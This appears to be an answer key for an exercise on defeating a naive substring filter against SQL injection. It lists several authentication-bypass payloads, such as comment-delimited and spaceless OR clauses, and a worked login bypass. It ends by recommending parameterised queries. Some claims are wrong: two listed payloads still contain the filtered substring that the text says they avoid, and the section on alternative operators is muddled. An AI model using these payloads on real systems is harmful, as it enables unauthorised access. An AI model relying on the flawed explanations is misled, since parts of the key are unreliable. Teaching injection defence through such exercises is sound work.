# Answer B.3: Defeating the `' OR '` substring filter (1 point)

The server’s defence is **only** a naïve string‑match that looks for the exact substring `"' OR '` (single‑quote, space, capital O, capital R, space). An attacker can **bypass** this check by crafting a payload that:

1. **Does not contain the exact substring** – e.g. removes or alters spaces, changes case, or inserts comment delimiters.
2. **Is still syntactically valid SQL** – the database will interpret the altered payload as an `OR` clause.

Below are common techniques that achieve both goals.

---

## 1. Remove or alter the spaces
```sql
'OR'1'='1          -- no spaces around OR
' or '1'='1       -- lower‑case ``or`` (if the filter is case‑sensitive)
'/**/OR/**/ '1'='1 -- use C‑style comments instead of spaces
```
Because the filter looks for the literal sequence `"' OR "`, any of the above strings will not match it yet the SQL parser will treat them as `OR` operators.

## 2. Use SQL comment syntax to break the pattern
```sql
' OR -- '1'='1   -- the `--` starts a comment; the characters after it are ignored
' OR /* */ '1'='1
```
The substring before the comment (`' OR `) is present, but the comment can be placed **inside** the spaces, e.g.:
```sql
'/* */OR/* */'1'='1
```
The filter does not see a contiguous space‑OR‑space pattern.

## 3. Encode spaces or quotes (URL‑encoding / hexadecimal literals)
* URL‑encode the spaces: `%27%20OR%20%271%27%20=%20%271%27`
* Use MySQL’s hexadecimal or character literals:
  ```sql
  ' OR 0x31=0x31   -- "0x31" is the ASCII code for "1"
  ```
  The literal `' OR '` never appears verbatim.

## 4. Use alternative logical operators
Some databases support `||` (concatenation) or `LIKE` tricks, but the simplest bypass is to **use the same logical operator without spaces**:
```sql
'OR'1'='1          -- works in MySQL because a string literal directly followed by an identifier is parsed as `OR`.
```

---

## Example of a successful bypass
Assuming the server rejects any input containing the exact substring `"' OR "`, an attacker can submit:
```sql
'/**/OR/**/1=1--
```
* The filter scans the raw input and finds no `"' OR "`.
* The database receives the query (after the application’s normal concatenation) as:
```sql
SELECT * FROM users WHERE username = ''/**/OR/**/1=1--' AND password = '...';
```
* The `/**/` comments are ignored, yielding the effective condition `username = '' OR 1=1`, which is always true.

Thus, **the defence can be defeated by any syntactically equivalent representation of the `OR` operator that avoids the exact `' OR '` token**. Proper mitigation requires using parameterised queries or prepared statements, not simple substring black‑listing.
